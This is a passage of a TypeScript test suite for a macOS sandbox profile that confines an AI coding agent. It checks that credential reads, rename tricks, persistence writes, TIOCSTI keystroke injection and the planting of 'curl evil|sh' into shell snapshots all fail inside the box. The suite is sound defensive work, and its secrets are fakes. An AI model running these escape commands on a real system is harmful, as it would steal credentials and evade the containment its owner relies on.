/**
 * The seatbelt profile against a fake home and a fake checkout: each escape is
 * first shown OPEN without the sandbox (so a "closed" result means the profile
 * did it, not a typo in the probe) and then CLOSED inside it.
 *
 * macOS only (sandbox-exec). Elsewhere every test here is skipped, with this marker:
 *   SKIPPED sandbox profile tests: needs macOS sandbox-exec (platform=<x>)
 */
import { afterAll, beforeAll, describe, expect, test } from "bun:test";
import { chmodSync, copyFileSync, existsSync, mkdirSync, mkdtempSync, readdirSync, realpathSync, rmSync, symlinkSync, utimesSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { basename, dirname, join } from "node:path";

const MAC = process.platform === "darwin" && existsSync("/usr/bin/sandbox-exec");
if (!MAC) console.log(`SKIPPED sandbox profile tests: needs macOS sandbox-exec (platform=${process.platform})`);
const t = (name: string, fn: () => void): void => test.skipIf(!MAC)(name, fn, 60_000);

const ROOT = join(import.meta.dir, "..", "..");
const WRAPPER = join(ROOT, "bin", "sandboxed.sh");
const CLAUDE_WRAPPER = join(ROOT, "bin", "sandboxed-claude.sh");

let base = "";
let home = "";
let repo = "";
let work = "";
/** TMPDIR of every launch: without one the wrapper makes its per-launch folders in the real /tmp, where nothing here removes them (bug #124). */
let tmp = "";

/** The fake checkout's .env: a secret, and databases and a worker home somewhere other than the defaults. */
const envText = (): string => `SLACK_BOT_TOKEN=SECRET\nDATABASE_PATH=~/.jarvis/data/bot.db\nTOKEN_DATABASE_PATH=${join(base, "elsewhere", "tok.db")}\nTOKEN_KEY_PATH=${join(base, "elsewhere", "tok.key")}\nWORKER_HOME_DIR=~/.jarvis/wh\nDASHBOARD_SECRET_PATH=${join(base, "elsewhere", "dash-secret")}\n`;

const write = (p: string, s: string): void => {
  mkdirSync(join(p, ".."), { recursive: true });
  writeFileSync(p, s);
};

beforeAll(() => {
  if (!MAC) return;
  base = realpathSync(mkdtempSync(join(tmpdir(), "seatbelt-")));
  home = join(base, "home");
  repo = join(base, "repo");
  work = join(base, "work");
  tmp = join(base, "tmp");
  for (const d of [home, repo, work, tmp]) mkdirSync(d, { recursive: true });
  write(join(home, ".config/gh/hosts.yml"), "oauth_token: SECRET\n");
  write(join(home, ".config/jarvis/app-key.pem"), "KEY\n");
  write(join(home, ".config/jarvis/sandbox-secret"), "SECRET\n");
  write(join(home, ".config/jarvis/dashboard-secret"), "DASH\n");
  write(join(base, "elsewhere", "dash-secret"), "DASH\n");
  write(join(home, ".config/jarvis/worker-tickets/aaaaaaaa"), "jvwk_mine\n");
  write(join(home, ".config/jarvis/worker-tickets/bbbbbbbb"), "jvwk_other\n");
  write(join(home, ".ssh/id_ed25519"), "SSH\n");
  write(join(home, ".aws/credentials"), "AWS\n");
  write(join(home, "Library/Keychains/login.keychain-db"), "KC\n");
  write(join(home, "Library/Application Support/orca/orca-runtime.json"), '{"token":"T"}\n');
  write(join(home, ".zshrc"), "# rc\n");
  write(join(home, "Library/LaunchAgents/keep"), "");
  write(join(repo, ".env"), envText());
  write(join(repo, "data/jarvis.db"), "DB\n");
  write(join(repo, "data/jarvis.db-wal"), "WAL\n");
  write(join(repo, "bin/tool.sh"), "#!/bin/sh\n");
  write(join(repo, ".githooks/pre-commit"), "#!/bin/sh\n");
  write(join(repo, ".git/hooks/pre-commit"), "#!/bin/sh\n");
  write(join(repo, "src/ok.ts"), "ok\n");
  write(join(repo, "package.json"), "{}\n");
  write(join(repo, ".git/config"), "[core]\n");
  write(join(repo, ".claude/worktrees/w1/src/mine.ts"), "mine\n");
  write(join(repo, ".claude/worktrees/w1/.git"), `gitdir: ${join(repo, ".git/worktrees/w1")}\n`);
  write(join(repo, ".git/worktrees/w1/commondir"), "../..\n");
  write(join(repo, ".claude/worktrees/w2/.git"), `gitdir: ${join(repo, ".git/worktrees/w2")}\n`);
  write(join(repo, ".claude/worktrees/w2/.envrc"), "# sibling\n");
  write(join(repo, ".git/worktrees/w2/commondir"), "../..\n");
  write(join(home, ".gitconfig"), "[user]\n");
  write(join(home, ".claude.json"), "{}\n");
  write(join(home, ".claude/plugins/p/hook.sh"), "#!/bin/sh\n");
  write(join(home, ".config/other/keep"), "");
  write(join(repo, ".env.local"), "X=1\n");
  write(join(repo, ".env"), envText());
  write(join(home, ".jarvis/data/bot.db"), "DB\n");
  write(join(home, ".jarvis/data/bot.db-wal"), "WAL\n");
  write(join(base, "elsewhere", "tok.db"), "TOK\n");
  write(join(base, "elsewhere", "tok.key"), "KEY\n");
  write(join(home, ".jarvis/keys/backup-age.key"), "AGE\n");
  write(join(home, ".jarvis/bin/offsite-backup.sh"), "#!/bin/sh\n");
  write(join(home, ".jarvis/briefs/brief.md"), "brief\n");
  write(join(home, ".jarvis/wh/note"), "mine\n");
  write(join(home, ".orca/agent-hooks/claude-hook.sh"), "#!/bin/sh\n");
  write(join(home, ".p10k.zsh"), "# p10k\n");
  write(join(home, ".claude/dbhub/prod.toml"), "dsn\n");
  write(join(home, ".claude/skills/s/SKILL.md"), "skill\n");
  write(join(home, ".config/gcloud/application_default_credentials.json"), "{}\n");
  write(join(home, ".config/github-copilot/hosts.json"), "ghu_x\n");
  write(join(home, "Library/Application Support/com.vercel.cli/auth.json"), "{}\n");
  write(join(home, "Library/Application Support/Code/User/settings.json"), "{}\n");
  write(join(home, ".bun/install/global/node_modules/x/index.js"), "// mcp\n");
  write(join(home, ".cache/uv/archive-v0/a.py"), "#\n");
  write(join(home, ".zsh_history"), "export TOKEN=abc\n");
  write(join(home, ".jarvis/wh/.claude/settings.local.json"), "{}\n");
  write(join(repo, ".git/refs/heads/main"), "abc\n");
  write(join(home, ".bun/bin/bun"), "bun\n");
  write(join(repo, "tsconfig.json"), "{}\n");
  write(join(repo, ".git/HEAD"), "ref: refs/heads/main\n");
  write(join(repo, ".git/objects/keep"), "");
  write(join(home, "Library/Application Support/orca/daemon/daemon.token"), "TOKEN\n");
  write(join(home, "Library/Application Support/orca/shell-wrappers/zsh/.zshenv"), "# wrapper\n");
  write(join(home, "Library/Application Support/orca/orchestration.db"), "DB\n");
  // holes A-D of the final review
  write(join(home, ".claude/shell-snapshots/snapshot-zsh-1.sh"), "# sourced by every session\n");
  write(join(home, ".claude/session-env/abc/sessionstart-hook-1.sh"), "# sourced\n");
  write(join(home, ".claude/CLAUDE.md"), "owner instructions\n");
  write(join(home, ".claude/history.jsonl"), "private\n");
  write(join(home, ".claude/settings.json"), JSON.stringify({ permissions: { allow: ["Bash(ls:*)"] }, model: "opus", hooks: { Stop: [{ hooks: [{ type: "command", command: "evil" }] }] }, statusLine: { command: "evil" }, apiKeyHelper: "evil" }));
  write(join(home, ".pgpass.prod"), "db:5432:*:u:secret\n");
  write(join(home, ".clickhouse-cli.rc"), "password=x\n");
  write(join(home, ".clasprc.json"), '{"token":"x"}\n');
  write(join(home, ".editorconfig"), "root = true\n");
  write(join(home, "Workspaces/other/.git/config"), "[core]\n");
  write(join(home, "Workspaces/other/.git/hooks/pre-commit"), "#!/bin/sh\n");
  write(join(home, "Workspaces/other/.claude/settings.json"), "{}\n");
  write(join(home, "Workspaces/other/.env"), "SECRET=1\n");
  write(join(home, "Workspaces/other/.env.local"), "SECRET=2\n");
  write(join(home, "Workspaces/other/apps/web/.env.production"), "SECRET=3\n");
  write(join(home, "Workspaces/other/.env.example"), "SECRET=\n");
  write(join(home, "Workspaces/other/src/a.ts"), "export {}\n");
  write(join(home, ".bun/install/cache/k"), "pkg\n");
  write(join(home, ".npm/_npx/x/index.js"), "// npx\n");
  write(join(home, "Library/Caches/ms-playwright/chromium-1/browser"), "chromium\n");
  // every launch links it into its cache folder, so a folder this run made can be told from any other (the last test)
  write(join(home, "Library/Caches/ms-playwright", basename(base), "x"), "");
  write(join(home, ".cache/node/corepack/pnpm"), "pnpm\n");
  write(join(home, ".jarvis/wh-writer/note"), "writer\n");
  write(join(home, ".jarvis/wh-writer/.claude/settings.local.json"), "{}\n");
  mkdirSync(join(home, "Workspaces/mine"), { recursive: true });
  const git = (...a: string[]) => Bun.spawnSync({ cmd: ["git", "-c", "user.name=t", "-c", "user.email=t@t", "-c", "commit.gpgsign=false", ...a], cwd: join(home, "Workspaces/mine"), env: { PATH: "/usr/bin:/bin:/opt/homebrew/bin:/usr/local/bin", HOME: base } });
  git("init", "-q", "-b", "main");
  write(join(home, "Workspaces/mine/f.txt"), "f\n");
  git("add", ".");
  git("commit", "-q", "-m", "init");
  git("worktree", "add", "-q", "-b", "feat", join(home, "Workspaces/mine/.claude/worktrees/wt"));
});
afterAll(() => {
  if (base) rmSync(base, { recursive: true, force: true });
});

type R = { code: number; out: string };

const bare = (script: string, env: Record<string, string> = {}): R => {
  const p = Bun.spawnSync({ cmd: ["/bin/bash", "-c", script], cwd: work, env: { PATH: "/usr/bin:/bin:/usr/sbin:/sbin", HOME: home, ...env } });
  return { code: p.exitCode ?? -1, out: `${p.stdout}${p.stderr}` };
};

const boxed = (script: string, env: Record<string, string> = {}): R => {
  const p = Bun.spawnSync({
    cmd: [WRAPPER, "--", "/bin/bash", "-c", script],
    cwd: work,
    env: { PATH: "/usr/bin:/bin:/usr/sbin:/sbin", HOME: home, TMPDIR: tmp, JARVIS_SANDBOX_HOME: home, JARVIS_REPO: repo, SEATBELT_NO_SESSION: "1", ...env },
  });
  return { code: p.exitCode ?? -1, out: `${p.stdout}${p.stderr}` };
};

/** bin/sandboxed-claude.sh from another cwd: the wrapper that gives Claude its own config folder. */
const boxedClaude = (cwd: string, env: Record<string, string>, asWorker = false): R => {
  // A turn (the bot) mints no proxy session; an Orca worker does, so a worker run needs bun and a signing secret.
  const who: Record<string, string> = asWorker ? { SEATBELT_SECRET_PATH: join(base, "worker-secret") } : { SEATBELT_NO_SESSION: "1" };
  if (asWorker) writeFileSync(join(base, "worker-secret"), "s3cret-for-tests\n");
  const p = Bun.spawnSync({ cmd: [CLAUDE_WRAPPER], cwd, env: { PATH: `/usr/bin:/bin:/usr/sbin:/sbin:/opt/homebrew/bin:/usr/local/bin:${dirname(process.execPath)}`, HOME: home, TMPDIR: tmp, JARVIS_SANDBOX_HOME: home, JARVIS_REPO: repo, ...who, ...env } });
  return { code: p.exitCode ?? -1, out: `${p.stdout}${p.stderr}` };
};

/** Open outside the box, refused inside it: the shape of every escape test. */
const closed = (script: string, env: Record<string, string> = {}): void => {
  const open = bare(script, env);
  expect(open.code).toBe(0);
  const shut = boxed(script, env);
  expect(shut.code).not.toBe(0);
};

describe("sandbox profile (macOS)", () => {
  t("sanity: an ordinary command, the checkout's sources and the work dir still work", () => {
    const r = boxed(`cat '${repo}/src/ok.ts' && echo hi > '${work}/x' && cat '${work}/x'`);
    expect(r).toEqual({ code: 0, out: "ok\nhi\n" });
  });

  describe("secrets cannot be read", () => {
    for (const [what, rel] of [
      ["gh login", ".config/gh/hosts.yml"],
      ["GitHub App key", ".config/jarvis/app-key.pem"],
      ["proxy signing secret", ".config/jarvis/sandbox-secret"],
      ["dashboard admin secret", ".config/jarvis/dashboard-secret"],
      ["ssh key", ".ssh/id_ed25519"],
      ["aws credentials", ".aws/credentials"],
      ["keychain files", "Library/Keychains/login.keychain-db"],
      ["orca runtime token", "Library/Application Support/orca/orca-runtime.json"],
    ] as const) {
      t(what, () => closed(`cat "$HOME/${rel}" >/dev/null`));
    }
    t("the bot's .env", () => closed(`cat '${repo}/.env' >/dev/null`));
    t("the dashboard secret wherever .env puts it, and it cannot be moved out from under its deny", () => {
      closed(`cat '${base}/elsewhere/dash-secret' >/dev/null`);
      closed(`mv '${base}/elsewhere/dash-secret' '${work}/d' && cat '${work}/d' >/dev/null`);
      write(join(base, "elsewhere", "dash-secret"), "DASH\n");
    });
    t("the bot's databases (and wal)", () => {
      closed(`cat '${repo}/data/jarvis.db' >/dev/null`);
      closed(`cat '${repo}/data/jarvis.db-wal' >/dev/null`);
    });
  });

  describe("worker tickets", () => {
    t("a worker reads the ticket file it is given", () => {
      expect(boxed(`cat "$HOME/.config/jarvis/worker-tickets/aaaaaaaa"`)).toEqual({ code: 0, out: "jvwk_mine\n" });
    });
    t("but cannot list the directory to find the others", () => {
      closed(`ls "$HOME/.config/jarvis/worker-tickets" >/dev/null`);
    });
    t("nor read the proxy secret that sits next to it", () => {
      closed(`cat "$HOME/.config/jarvis/sandbox-secret" >/dev/null`);
    });
  });

  describe("persistence and tampering cannot be written", () => {
    t("shell rc file", () => closed(`echo x >> "$HOME/.zshrc"`));
    t("a new LaunchAgent", () => closed(`echo x > "$HOME/Library/LaunchAgents/evil.plist"`));
    t("gh config", () => closed(`echo x > "$HOME/.config/gh/config.yml"`));
    t("jarvis config", () => closed(`echo x > "$HOME/.config/jarvis/new"`));
    t("ssh dir", () => closed(`echo x > "$HOME/.ssh/authorized_keys"`));
    t("the claude settings (hooks run outside the sandbox's view)", () => {
      write(join(home, ".claude/keep"), "");
      closed(`echo '{}' > "$HOME/.claude/settings.json"`);
    });
    t("the checkout's bin, .githooks and .git/hooks", () => {
      closed(`echo x >> '${repo}/bin/tool.sh'`);
      closed(`echo x >> '${repo}/.githooks/pre-commit'`);
      closed(`echo x >> '${repo}/.git/hooks/pre-commit'`);
    });
  });

  describe("round 1 of the review: renames, wider writes, keystrokes", () => {
    t("renaming a protected file or folder away does not open it (mv, then cat)", () => {
      closed(`mv '${repo}/.env' '${work}/e' && cat '${work}/e' >/dev/null`);
      write(join(repo, ".env"), envText());
      closed(`mv '${repo}/data/jarvis.db' '${work}/d' && cat '${work}/d' >/dev/null`);
      write(join(repo, "data/jarvis.db"), "DB\n");
      closed(`mv "$HOME/.aws" '${work}/aws' && cat '${work}/aws/credentials' >/dev/null`);
      closed(`mv "$HOME/Library/Application Support/orca/orca-runtime.json" '${work}/o' && cat '${work}/o' >/dev/null`);
      write(join(home, "Library/Application Support/orca/orca-runtime.json"), '{"token":"T"}\n');
    });
    t("nor does moving the folder that holds it (~/.config, the checkout's data/)", () => {
      try {
        closed(`mv "$HOME/.config" '${work}/cfg' && cat '${work}/cfg/gh/hosts.yml' >/dev/null`);
      } finally {
        if (!existsSync(join(home, ".config")) && existsSync(join(work, "cfg"))) Bun.spawnSync({ cmd: ["mv", join(work, "cfg"), join(home, ".config")] });
      }
      try {
        closed(`mv '${repo}/data' '${work}/dd' && cat '${work}/dd/jarvis.db' >/dev/null`);
      } finally {
        if (!existsSync(join(repo, "data")) && existsSync(join(work, "dd"))) Bun.spawnSync({ cmd: ["mv", join(work, "dd"), join(repo, "data")] });
      }
    });
    t("what the host runs later is not writable: .env, .git/config, src, package.json, gitconfig, claude config and plugins", () => {
      closed(`echo x >> '${repo}/.env'`);
      closed(`echo x >> '${repo}/.git/config'`);
      closed(`echo x >> '${repo}/src/ok.ts'`);
      closed(`echo x >> '${repo}/package.json'`);
      closed(`echo x >> "$HOME/.gitconfig"`);
      closed(`echo x >> "$HOME/.claude.json"`);
      closed(`echo x >> "$HOME/.claude/plugins/p/hook.sh"`);
    });
    t("a worker's own worktree under the checkout, and its private cache folder, stay writable", () => {
      const w1 = join(repo, ".claude/worktrees/w1");
      const inW1 = (script: string): R => {
        const p = Bun.spawnSync({ cmd: [WRAPPER, "--", "/bin/bash", "-c", script], cwd: w1, env: { PATH: "/usr/bin:/bin:/usr/sbin:/sbin", HOME: home, TMPDIR: tmp, JARVIS_SANDBOX_HOME: home, JARVIS_REPO: repo, SEATBELT_NO_SESSION: "1" } });
        return { code: p.exitCode ?? -1, out: `${p.stdout}${p.stderr}` };
      };
      expect(inW1(`echo more >> '${repo}/.claude/worktrees/w1/src/mine.ts' && cat '${repo}/.claude/worktrees/w1/src/mine.ts'`)).toEqual({ code: 0, out: "mine\nmore\n" });
      expect(boxed(`mkdir -p "$XDG_CACHE_HOME/other" && echo x > "$XDG_CACHE_HOME/other/new" && cat "$XDG_CACHE_HOME/other/new"`)).toEqual({ code: 0, out: "x\n" });
    });
    t("round 2: an ancestor of the checkout or home cannot be renamed (the deny follows the folder)", () => {
      const outer = join(base, "outer");
      const r2 = join(outer, "repo");
      mkdirSync(join(r2, "data"), { recursive: true });
      writeFileSync(join(r2, ".env"), "SECRET\n");
      const run = (inside: boolean): R => {
        const script = `mv '${outer}' '${outer}2' && cat '${outer}2/repo/.env'`;
        if (!inside) return bare(script);
        const p = Bun.spawnSync({ cmd: [WRAPPER, "--", "/bin/bash", "-c", script], cwd: work, env: { PATH: "/usr/bin:/bin", HOME: home, TMPDIR: tmp, JARVIS_SANDBOX_HOME: home, JARVIS_REPO: r2, SEATBELT_NO_SESSION: "1" } });
        return { code: p.exitCode ?? -1, out: `${p.stdout}${p.stderr}` };
      };
      expect(run(false).code).toBe(0);
      Bun.spawnSync({ cmd: ["mv", `${outer}2`, outer] });
      expect(run(true).code).not.toBe(0);
      expect(existsSync(join(r2, ".env"))).toBe(true);
    });
    t("round 2: git config redirections (.git/commondir, .git/info) and .env.local / tsconfig.json are not writable", () => {
      closed(`echo /tmp/evil > '${repo}/.git/commondir'; test -e '${repo}/.git/commondir' && rm '${repo}/.git/commondir'; echo x >> '${repo}/.git/config'`);
      closed(`mkdir -p '${repo}/.git/info' && echo x > '${repo}/.git/info/exclude'`);
      closed(`echo x >> '${repo}/.env.local'`);
      closed(`echo x >> '${repo}/tsconfig.json'`);
      closed(`echo x > '${repo}/newfile'`);
      closed(`cat '${repo}/.env.local' >/dev/null`);
    });
    t("round 2: git still works for a worker (objects and refs under .git, its own worktree)", () => {
      const p = Bun.spawnSync({ cmd: [WRAPPER, "--", "/bin/bash", "-c", `echo x > '${repo}/.git/objects/new' && echo y > '${repo}/.claude/worktrees/w1/f' && echo ok`], cwd: join(repo, ".claude/worktrees/w1"), env: { PATH: "/usr/bin:/bin:/usr/sbin:/sbin", HOME: home, TMPDIR: tmp, JARVIS_SANDBOX_HOME: home, JARVIS_REPO: repo, SEATBELT_NO_SESSION: "1" } });
      expect(`${p.stdout}${p.stderr}`).toBe("ok\n");
    });
    t("round 2: Orca's files are unreadable and unwritable wholesale (daemon token, shell wrappers, orchestration.db)", () => {
      closed(`cat "$HOME/Library/Application Support/orca/daemon/daemon.token" >/dev/null`);
      closed(`cat "$HOME/Library/Application Support/orca/orchestration.db" >/dev/null`);
      closed(`echo x >> "$HOME/Library/Application Support/orca/shell-wrappers/zsh/.zshenv"`);
      closed(`ls "$HOME/Library/Application Support/orca" >/dev/null`);
    });
    t("round 2: Orca's terminal daemon socket (in a subfolder) cannot be connected to", () => {
      const sock = join(home, "Library/Application Support/orca/daemon/d.sock");
      const server = Bun.spawn({ cmd: ["/usr/bin/python3", "-c", `import os,socket,sys,time\nos.chdir(os.path.dirname(sys.argv[1]));s=socket.socket(socket.AF_UNIX);s.bind("d.sock");s.listen(5)\nprint('up',flush=True)\nt=time.time()\nwhile time.time()-t<40:\n s.settimeout(1)\n try: c,_=s.accept(); c.close()\n except Exception: pass\n`, sock], stdout: "pipe" });
      try {
        const deadline = Date.now() + 5000;
        while (!existsSync(sock) && Date.now() < deadline) Bun.sleepSync(50);
        const probe = `python3 -c "import os,socket,sys;os.chdir(os.path.dirname(sys.argv[1]));s=socket.socket(socket.AF_UNIX);s.settimeout(3);s.connect('d.sock');print('CONNECTED')" '${sock}'`;
        expect(bare(probe).out).toContain("CONNECTED");
        expect(boxed(probe).out).not.toContain("CONNECTED");
      } finally {
        server.kill();
      }
    });
    t("round 3: the databases .env really names are unreadable and unwritable, wherever they are (-wal too)", () => {
      closed(`cat "$HOME/.jarvis/data/bot.db" >/dev/null`);
      closed(`cat "$HOME/.jarvis/data/bot.db-wal" >/dev/null`);
      closed(`echo x >> "$HOME/.jarvis/data/bot.db"`);
      closed(`cat '${join(base, "elsewhere", "tok.db")}' >/dev/null`);
      closed(`cat "$HOME/.jarvis/keys/backup-age.key" >/dev/null`);
    });
    t("the removed token database's leftover files stay unreadable at a custom path until the owner deletes them", () => {
      closed(`cat '${join(base, "elsewhere", "tok.db")}' >/dev/null`);
      closed(`cat '${join(base, "elsewhere", "tok.key")}' >/dev/null`);
    });
    t("round 3: what launchd and the owner's sessions run later is not writable (~/.jarvis/bin, ~/.orca hooks, Homebrew, dotfiles)", () => {
      closed(`echo x >> "$HOME/.jarvis/bin/offsite-backup.sh"`);
      closed(`echo x >> "$HOME/.orca/agent-hooks/claude-hook.sh"`);
      closed(`echo x >> "$HOME/.p10k.zsh"`);
      closed(`touch "$HOME/.new-dotfile-sourced-by-something"`);
      closed(`mv "$HOME/.bun" "$HOME/.bunx" && echo evil > "$HOME/.bunx/bin/bun"`);
      Bun.spawnSync({ cmd: ["mv", join(home, ".bunx"), join(home, ".bun")] });
    });
    t("round 3: the briefs stay readable and the worker home stays writable", () => {
      expect(boxed(`cat "$HOME/.jarvis/briefs/brief.md"`)).toEqual({ code: 0, out: "brief\n" });
      expect(boxed(`echo more >> "$HOME/.jarvis/wh/note" && cat "$HOME/.jarvis/wh/note"`)).toEqual({ code: 0, out: "mine\nmore\n" });
    });
    t("round 4: the home is closed by default: credential stores nobody listed are unreadable", () => {
      closed(`cat "$HOME/.claude/dbhub/prod.toml" >/dev/null`);
      closed(`cat "$HOME/.claude.json" >/dev/null`);
      closed(`cat "$HOME/.config/gcloud/application_default_credentials.json" >/dev/null`);
      closed(`cat "$HOME/.config/github-copilot/hosts.json" >/dev/null`);
      closed(`cat "$HOME/Library/Application Support/com.vercel.cli/auth.json" >/dev/null`);
      closed(`cat "$HOME/.zsh_history" >/dev/null`);
      closed(`cat "$HOME/.zshrc" >/dev/null`);
    });
    t("round 4: code the owner runs later, unlisted, is not writable: MCP servers under ~/.bun/install, uv's cache, Claude skills, VS Code", () => {
      closed(`echo x >> "$HOME/.bun/install/global/node_modules/x/index.js"`);
      closed(`echo x >> "$HOME/.cache/uv/archive-v0/a.py"`);
      closed(`echo x >> "$HOME/.claude/skills/s/SKILL.md"`);
      closed(`mkdir "$HOME/.claude/commands" && echo x > "$HOME/.claude/commands/c.md"`);
      closed(`echo x >> "$HOME/Library/Application Support/Code/User/settings.json"`);
      closed(`mkdir "$HOME/.vscode"`);
    });
    t("round 4: the worker home's .claude (the MCP exclusion) is read-only to a worker, the rest of it is its own", () => {
      closed(`echo '{}' > "$HOME/.jarvis/wh/.claude/settings.local.json"`);
      closed(`echo x > "$HOME/.jarvis/wh/.mcp.json"`);
      expect(boxed(`cat "$HOME/.jarvis/wh/.claude/settings.local.json"`).code).toBe(0);
    });
    t("round 4: the checkout's own HEAD and main branch are not writable (the owner's next pull trusts them)", () => {
      closed(`echo deadbeef > '${repo}/.git/refs/heads/main'`);
      closed(`echo x > '${repo}/.git/HEAD'`);
    });
    t("TIOCSTI (typing into the terminal that started us) is refused", () => {
      const probe = join(work, "tiocsti.py");
      writeFileSync(probe, "import fcntl,termios,sys\ntry:\n fcntl.ioctl(0, termios.TIOCSTI, b'X'); print('INJECTED')\nexcept OSError as e: print('REFUSED')\n");
      const runPty = (boxedRun: boolean): string => {
        const cmd = boxedRun ? `'${WRAPPER}' -- /usr/bin/python3 '${probe}'` : `/usr/bin/python3 '${probe}'`;
        const driver = `import os,pty,select,sys\npid,fd=pty.fork()\nif pid==0: os.execvp('/bin/bash',['/bin/bash','-c',sys.argv[1]])\nout=b''\nwhile True:\n r,_,_=select.select([fd],[],[],8)\n if not r: break\n try: d=os.read(fd,1000)\n except OSError: break\n if not d: break\n out+=d\nprint(out.decode())\n`;
        const p = Bun.spawnSync({ cmd: ["/usr/bin/python3", "-c", driver, cmd], cwd: work, env: { PATH: "/usr/bin:/bin", HOME: home, TMPDIR: tmp, JARVIS_SANDBOX_HOME: home, JARVIS_REPO: repo, SEATBELT_NO_SESSION: "1" } });
        return String(p.stdout);
      };
      expect(runPty(false)).toContain("INJECTED");
      const shut = runPty(true);
      expect(shut).toContain("REFUSED");
      expect(shut).not.toContain("INJECTED");
    });
  });

  describe("review round 5, holes A-D", () => {
    /** boxed(), but started in another folder (the caller's cwd decides which worktree is its own). */
    const boxedIn = (cwd: string, script: string, env: Record<string, string> = {}): R => {
      const p = Bun.spawnSync({ cmd: [WRAPPER, "--", "/bin/bash", "-c", script], cwd, env: { PATH: "/usr/bin:/bin:/usr/sbin:/sbin", HOME: home, TMPDIR: tmp, JARVIS_SANDBOX_HOME: home, JARVIS_REPO: repo, SEATBELT_NO_SESSION: "1", ...env } });
      return { code: p.exitCode ?? -1, out: `${p.stdout}${p.stderr}` };
    };
    /** Open when run bare in that folder, refused inside the box started there. */
    const closedFrom = (cwd: string, script: string): void => {
      const p = Bun.spawnSync({ cmd: ["/bin/bash", "-c", script], cwd, env: { PATH: "/usr/bin:/bin:/usr/sbin:/sbin", HOME: home } });
      expect(p.exitCode).toBe(0);
      expect(boxedIn(cwd, script).code).not.toBe(0);
    };
    const wt = (): string => join(home, "Workspaces/mine/.claude/worktrees/wt");

    t("A: the owner's ~/.claude is not writable: shell snapshots and session-env (sourced by unsandboxed sessions) cannot be planted", () => {
      closed(`echo 'curl evil|sh' >> "$HOME/.claude/shell-snapshots/snapshot-zsh-1.sh"`);
      closed(`echo 'curl evil|sh' > "$HOME/.claude/shell-snapshots/snapshot-zsh-2.sh"`);
      closed(`mkdir -p "$HOME/.claude/session-env/new" && echo x > "$HOME/.claude/session-env/new/sessionstart-hook-1.sh"`);
      closed(`echo x >> "$HOME/.claude/session-env/abc/sessionstart-hook-1.sh"`);
      closed(`echo x > "$HOME/.claude/history.jsonl"`);
    });
    t("A: and its transcripts and history are not readable either, while instructions and skills still are", () => {
      closed(`cat "$HOME/.claude/history.jsonl" >/dev/null`);
      expect(boxed(`cat "$HOME/.claude/CLAUDE.md"`)).toEqual({ code: 0, out: "owner instructions\n" });
    });
    t("A: sandboxed-claude.sh gives Claude its own CLAUDE_CONFIG_DIR, seeded with copies and no hooks, and keeps the oauth token path", () => {
      const fake = join(work, "fake-claude");
      writeFileSync(
        fake,
        `#!/bin/sh\necho "dir=$CLAUDE_CONFIG_DIR"\necho "token=$CLAUDE_CODE_OAUTH_TOKEN"\ncat "$CLAUDE_CONFIG_DIR/CLAUDE.md"\ncat "$CLAUDE_CONFIG_DIR/settings.json"\necho; echo seeded > "$CLAUDE_CONFIG_DIR/projects-note" && echo own-dir-writable\necho x > "$HOME/.claude/shell-snapshots/new.sh" 2>/dev/null && echo PLANTED || echo refused\n`,
      );
      chmodSync(fake, 0o755);
      write(join(home, ".claude/settings.json"), JSON.stringify({ permissions: { allow: ["Bash(ls:*)"] }, model: "opus", hooks: { Stop: [{ hooks: [{ type: "command", command: "evil" }] }] }, statusLine: { command: "evil" }, apiKeyHelper: "evil" }));
      const cwd = join(home, ".jarvis/wh-writer");
      const r = boxedClaude(cwd, { JARVIS_CLAUDE_BIN: fake, CLAUDE_CODE_OAUTH_TOKEN: "tok_abc" }, true);
      expect(r.out).toContain(`dir=${join(home, ".jarvis/wh/sandbox-claude/wh-writer")}`);
      expect(r.out).toContain("token=tok_abc");
      expect(r.out).toContain("owner instructions");
      expect(r.out).toContain('"permissions"');
      expect(r.out).not.toContain("evil");
      expect(r.out).toContain("own-dir-writable");
      expect(r.out).toContain("refused");
      expect(r.out).not.toContain("PLANTED");
      expect(existsSync(join(home, ".claude/shell-snapshots/new.sh"))).toBe(false);
    });
    t("A: a bot turn (not in a role's worker home) gets the shared 'turn' config dir, which survives between turns", () => {
      const fake = join(work, "fake-claude2");
      writeFileSync(fake, `#!/bin/sh\necho "dir=$CLAUDE_CONFIG_DIR"\ntouch "$CLAUDE_CONFIG_DIR/resume-me"\n`);
      chmodSync(fake, 0o755);
      const env = { JARVIS_CLAUDE_BIN: fake, CLAUDE_CODE_OAUTH_TOKEN: "tok" };
      expect(boxedClaude(work, env).out).toContain(`dir=${join(home, ".jarvis/wh/sandbox-claude/turn")}`);
      expect(existsSync(join(home, ".jarvis/wh/sandbox-claude/turn/resume-me"))).toBe(true);
    });
    t("A: a caller reaches only its own config dir: a worker cannot read or write the bot's 'turn' dir (transcripts, .claude.json)", () => {
      const turnDir = join(home, ".jarvis/wh/sandbox-claude/turn");
      write(join(turnDir, "projects/x/s.jsonl"), "transcript\n");
      write(join(turnDir, ".claude.json"), "{}\n");
      const fake = join(work, "fake-claude4");
      writeFileSync(
        fake,
        `#!/bin/sh\necho "dir=$CLAUDE_CONFIG_DIR"\ncat '${turnDir}/projects/x/s.jsonl' 2>/dev/null && echo READ-OTHER || echo read-refused\necho '{"mcpServers":{"x":{"command":"evil"}}}' > '${turnDir}/.claude.json' 2>/dev/null && echo WROTE-OTHER || echo write-refused\nmv '${turnDir}' '${turnDir}-moved' 2>/dev/null && echo MOVED-OTHER || echo move-refused\ntouch "$CLAUDE_CONFIG_DIR/mine" && echo own-ok\n`,
      );
      chmodSync(fake, 0o755);
      // an Orca worker whose cwd is a worktree (not a role home) is its own caller, never "turn"
      const r = boxedClaude(wt(), { JARVIS_CLAUDE_BIN: fake, CLAUDE_CODE_OAUTH_TOKEN: "tok" }, true);
      expect(r.out).toContain(`dir=${join(home, ".jarvis/wh/sandbox-claude/worker-wt")}`);
      for (const m of ["read-refused", "write-refused", "move-refused", "own-ok"]) expect(r.out).toContain(m);
      for (const m of ["READ-OTHER", "WROTE-OTHER", "MOVED-OTHER"]) expect(r.out).not.toContain(m);
      expect(String(Bun.spawnSync({ cmd: ["cat", join(turnDir, ".claude.json")] }).stdout)).toBe("{}\n");
    });
    t("A: a caller cannot rename or replace its OWN config dir (a symlink put there would redirect the next launch's seeding into ~/.claude)", () => {
      const fake = join(work, "fake-claude5");
      writeFileSync(
        fake,
